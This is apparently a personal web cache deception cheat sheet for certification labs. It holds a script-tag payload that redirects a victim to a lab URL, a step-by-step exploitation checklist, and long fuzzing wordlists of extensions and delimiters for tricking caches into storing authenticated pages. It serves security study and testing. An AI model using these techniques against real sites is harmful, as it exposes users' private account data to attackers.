# Web Cache Deception

#### Payloads:

1. Exploits to victim
    - `<script>document.location="https://YOUR-LAB-ID.web-security-academy.net/my-account/wcd.js"</script>`

#### **Recon:**

- [ ]  Does the app use a cache (check `X-Cache`, `Age`, `CF-Cache-Status`, `Via` headers)?
- [ ]  Are there authenticated endpoints returning sensitive data (`/account`, `/profile`, `/settings`, `/api/user`)?
- [ ]  Does the cache key include the full path, or just extension/prefix?

```jsx
🔍 Web Cache Deception — BSCP Checklist

💡 Work through each step in order. Stop at the first win and jump to Step 8.

─────────────────────────────────────
STEP 1 — Confirm a cache exists
─────────────────────────────────────
☐ Check for X-Cache: hit/miss in response headers
☐ Check for Age: header (non-zero = cached)
☐ Check CF-Cache-Status, Via, Surrogate-Control
☐ Send same request twice — miss → hit confirms cache

─────────────────────────────────────
STEP 2 — Find sensitive target endpoints
─────────────────────────────────────
☐ Browse logged in, open Burp HTTP history
☐ Look for /my-account, /profile, /settings, /api/me
☐ Confirm response contains API key, CSRF token, or PII

─────────────────────────────────────
STEP 3 — Identify cache rules
─────────────────────────────────────
☐ Filter Burp history: 2xx + JS/CSS/image MIME types
☐ Note static extensions: .js .css .png .ico .woff .json
☐ Note static directory prefixes: /static/ /assets/ /resources/
☐ Note exact-match files: robots.txt, favicon.ico, index.html
☐ Confirm a resource is cached (Age / X-Cache: hit)

─────────────────────────────────────
STEP 4 — Test path mapping
─────────────────────────────────────
☐ GET /my-account/abc → 200 with data = abstraction vuln ✅ skip to Step 8
☐ GET /my-accountabc → 200 = no-slash abstraction
☐ Both 404? → move to Step 5

─────────────────────────────────────
STEP 5 — Test delimiter discrepancies
─────────────────────────────────────
☐ Intruder: payload /my-account§§abc, uncheck URL-encode
☐ Fuzz: ; ? # . %00 %0a ~ ! @ + * from delimiter wordlist
☐ 200 with account data = origin treats char as delimiter
☐ Now test cache doesn't treat the same char as a delimiter
☐ GET /my-account;abc.js → cache hit + data = exploitable ✅
☐ Note: ? and # must be encoded (%3f / %23) — browsers strip them

─────────────────────────────────────
STEP 6 — Test normalization discrepancies
─────────────────────────────────────
☐ POST /aaa/..%2fmy-account → 200 = origin decodes/resolves ✅
☐ Try %2e%2e%2f or encode the dot if above fails
☐ GET /aaa/..%2fresources/js/file.js → still cached = cache normalizes
☐ GET /resources/..%2fjs/file.js → not cached = cache decodes
☐ Confirm prefix rule: GET /resources/aaaa → still cached

─────────────────────────────────────
STEP 7 — Test exact-match cache rules
─────────────────────────────────────
☐ Confirm exact-match file is cached: robots.txt or favicon.ico
☐ Need delimiter (Step 5) + normalization (Step 6) both confirmed
☐ Craft: /my-account;/../favicon.ico
☐ Confirm cache stores it, then retrieve unauthenticated

─────────────────────────────────────
STEP 8 — Confirm exploitability
─────────────────────────────────────
☐ Make a victim (authed) request the crafted URL
☐ Immediately request the same URL unauthenticated as the attacker
☐ Verify victim's private data is returned to you ✅
☐ Check TTL (Age / max-age) — retrieve before expiry

─────────────────────────────────────
⚠️ Gotchas
─────────────────────────────────────
☐ Always uncheck URL-encode in Intruder when fuzzing delimiters
☐ ? and # stripped by browsers — only work encoded in crafted URLs
☐ 404 not cached ≠ no prefix rule (some caches skip caching errors)
☐ Test each cache layer separately — CDN vs reverse proxy may differ
☐ Act fast — TTL expiry kills the evidence
```

#### File extension

```jsx
.css
.js
.svg
.asp
.aspx
.atom
.bak
.bin
.cgi
.csv
.do
.eot
.exe
.fake.js
.gif
.html
.ico
.jpg
.jpeg
.json
.jsp
.mp3
.mp4
.old
.pdf
.php
.png
.rss
.tar.gz
.tmp
.ttf
.txt
.webm
.woff
.woff2
.xml
.zip
.7z
```

#### Advanced testing

```jsx
.js/*
.css/*
.jpeg/*
.jpg/*
.png/*
.gif/*
.woff/*
.woff2/*
.ttf/*
.otf/*
.svg/*
.html/*
.xml/*
.json/*
.mp4/*
.webm/*
.ico/*
.txt/*
.pdf/*
.doc/*
.xls/*
.ppt/*
.mp3/*
.ogg/*
.wav/*
.csv/*
.swf/*
.zip/*
.tar/*
.gz/*
.bz2/*
.7z/*
.webp/*
.bmp/*
.mpg/*
.avi/*
.mkv/*
.flv/*
.wmv/*
.ogg/*
.weba/*
.srt/*
.vtt/*
.rss/*
.atom/*
.webmanifest/*
.appcache/*
.ico/*
.jsonld/*
.webmanifest/*
.manifest/*
.yaml/*
.log/*
.jar/*
.webloc/*
.plist/*
.mpg2/*
.mk3d/*
.webm/*
.shtml/*
.xhtml/*
.phtml/*
.jsp/*
.aspx/*
.slim/*
.md/*
.txt/*
.woff/*
.woff2/*
.json/*
.map/*
.yml/*
.yaml/*
```

#### Cache keys with query parameters

```jsx
.js?test=123
.css?test=123
.jpeg?test=123
.jpg?test=123
.png?test=123
.gif?test=123
.woff?test=123
.woff2?test=123
.ttf?test=123
.otf?test=123
.svg?test=123
.html?test=123
.xml?test=123
.json?test=123
.mp4?test=123
.webm?test=123
.ico?test=123
.txt?test=123
.pdf?test=123
.doc?test=123
.xls?test=123
.ppt?test=123
.mp3?test=123
.ogg?test=123
.wav?test=123
.csv?test=123
.swf?test=123
.zip?test=123
.tar?test=123
.gz?test=123
.bz2?test=123
.7z?test=123
.webp?test=123
.bmp?test=123
.mpg?test=123
.avi?test=123
.mkv?test=123
.flv?test=123
.wmv?test=123
.ogg?test=123
.weba?test=123
.srt?test=123
.vtt?test=123
.rss?test=123
.atom?test=123
.webmanifest?test=123
.appcache?test=123
.ico?test=123
.jsonld?test=123
.webmanifest?test=123
.manifest?test=123
.yaml?test=123
.log?test=123
.jar?test=123
.webloc?test=123
.plist?test=123
.mpg2?test=123
.mk3d?test=123
.webm?test=123
.shtml?test=123
.xhtml?test=123
.phtml?test=123
.jsp?test=123
.aspx?test=123
.slim?test=123
.md?test=123
.txt?test=123
.woff?test=123
.woff2?test=123
.json?test=123
.map?test=123
.yml?test=123
.yaml?test=123
```

#### Special Delimiters

```jsx
;.js?test=123
;.css?test=123
;.jpeg?test=123
;.jpg?test=123
;.png?test=123
;.gif?test=123
;.woff?test=123
;.woff2?test=123
;.ttf?test=123
;.otf?test=123
;.svg?test=123
;.html?test=123
;.xml?test=123
;.json?test=123
;.mp4?test=123
;.webm?test=123
;.ico?test=123
;.txt?test=123
;.pdf?test=123
;.doc?test=123
;.xls?test=123
;.ppt?test=123
;.mp3?test=123
;.ogg?test=123
;.wav?test=123
;.csv?test=123
;.swf?test=123
;.zip?test=123
;.tar?test=123
;.gz?test=123
;.bz2?test=123
;.7z?test=123
;.webp?test=123
;.bmp?test=123
;.mpg?test=123
;.avi?test=123
;.mkv?test=123
;.flv?test=123
;.wmv?test=123
;.ogg?test=123
;.weba?test=123
;.srt?test=123
;.vtt?test=123
;.rss?test=123
;.atom?test=123
;.webmanifest?test=123
;.appcache?test=123
;.ico?test=123
;.jsonld?test=123
;.webmanifest?test=123
;.manifest?test=123
;.yaml?test=123
;.log?test=123
;.jar?test=123
;.webloc?test=123
;.plist?test=123
;.mpg2?test=123
;.mk3d?test=123
;.webm?test=123
;.shtml?test=123
;.xhtml?test=123
;.phtml?test=123
;.jsp?test=123
;.aspx?test=123
;.slim?test=123
;.md?test=123
;.txt?test=123
;.woff?test=123
;.woff2?test=123
;.json?test=123
;.map?test=123
;.yml?test=123
;.yaml?test=123
```

#### **Delimiters and Special Characters**

```jsx
!
"
#
$
%
&
'
(
)
*
+
,
-
.
/
:
;
<
=
>
?
@
[
\
]
^
_
`
{
|
}
~
%21
%22
%23
%24
%25
%26
%27
%28
%29
%2A
%2B
%2C
%2D
%2E
%2F
%3A
%3B
%3C
%3D
%3E
%3F
%40
%5B
%5C
%5D
%5E
%5F
%60
%7B
%7C
%7D
%7E
```

**Encoded Delimiter Testing**

```jsx
%60.js?test=123
%60.css?test=123
%60.jpeg?test=123
%60.jpg?test=123
%60.png?test=123
%60.gif?test=123
%60.woff?test=123
%60.woff2?test=123
%60.ttf?test=123
%60.otf?test=123
%60.svg?test=123
%60.html?test=123
%60.xml?test=123
%60.json?test=123
%60.mp4?test=123
%60.webm?test=123
%60.ico?test=123
%60.txt?test=123
%60.pdf?test=123
%60.doc?test=123
%60.xls?test=123
%60.ppt?test=123
%60.mp3?test=123
%60.ogg?test=123
%60.wav?test=123
%60.csv?test=123
%60.swf?test=123
%60.zip?test=123
%60.tar?test=123
%60.gz?test=123
%60.bz2?test=123
%60.7z?test=123
%60.webp?test=123
%60.bmp?test=123
%60.mpg?test=123
%60.avi?test=123
%60.mkv?test=123
%60.flv?test=123
%60.wmv?test=123
%60.ogg?test=123
%60.weba?test=123
%60.srt?test=123
%60.vtt?test=123
%60.rss?test=123
%60.atom?test=123
%60.webmanifest?test=123
%60.appcache?test=123
%60.ico?test=123
%60.jsonld?test=123
%60.webmanifest?test=123
%60.manifest?test=123
%60.yaml?test=123
%60.log?test=123
%60.jar?test=123
%60.webloc?test=123
%60.plist?test=123
%60.mpg2?test=123
%60.mk3d?test=123
%60.webm?test=123
%60.shtml?test=123
%60.xhtml?test=123
%60.phtml?test=123
%60.jsp?test=123
%60.aspx?test=123
%60.slim?test=123
%60.md?test=123
%60.txt?test=123
%60.woff?test=123
%60.woff2?test=123
%60.json?test=123
%60.map?test=123
%60.yml?test=123
%60.yaml?test=123
```

- [ ]  How does the backend handle extra path info (e.g., `/profile/nonexistent.css`, `/profile;.css`, `/profile%2f..%2fstatic.js`)?
- [ ]  Does appending a fake static extension to a dynamic URL still return the dynamic page (path confusion)?
- [ ]  Are static file rules based on extension, regex, or directory prefix (check cache config docs if available)?

#### Key Notes to remember:

1. always check what framework backend uses, according to that, delimiters work. [;]
2. Encoded characters are also sometimes used as delimiters.
3. Headers to Analyze

![image.png](Web%20Cache%20Deception/image.png)

#### **Cache keys:**

means, it includes URL path and query parameters, but it can also include a variety of other elements like headers and content types.

![image.png](Web%20Cache%20Deception/image%201.png)

If the incoming request's cache key matches that of a previous request, the cache considers them to be equivalent and serves a copy of the cached response.

#### Cache rules:

determine what can be cached and for how long.

: often set up to store static resources, which generally don’t change frequently and are reused across multiple pages.

**static file extension rules:** for ex.) `.css` for stylesheets or `.js` for JavaScript files

**Static directory rules -** these are often used to target specific directories that contain only static resources. 

for ex.) `/static` `/assets` 

**File name rules:** match specific file names to target files that are universally required for web operations and changes rarely, such as `robots.txt` and `favicon.ico`
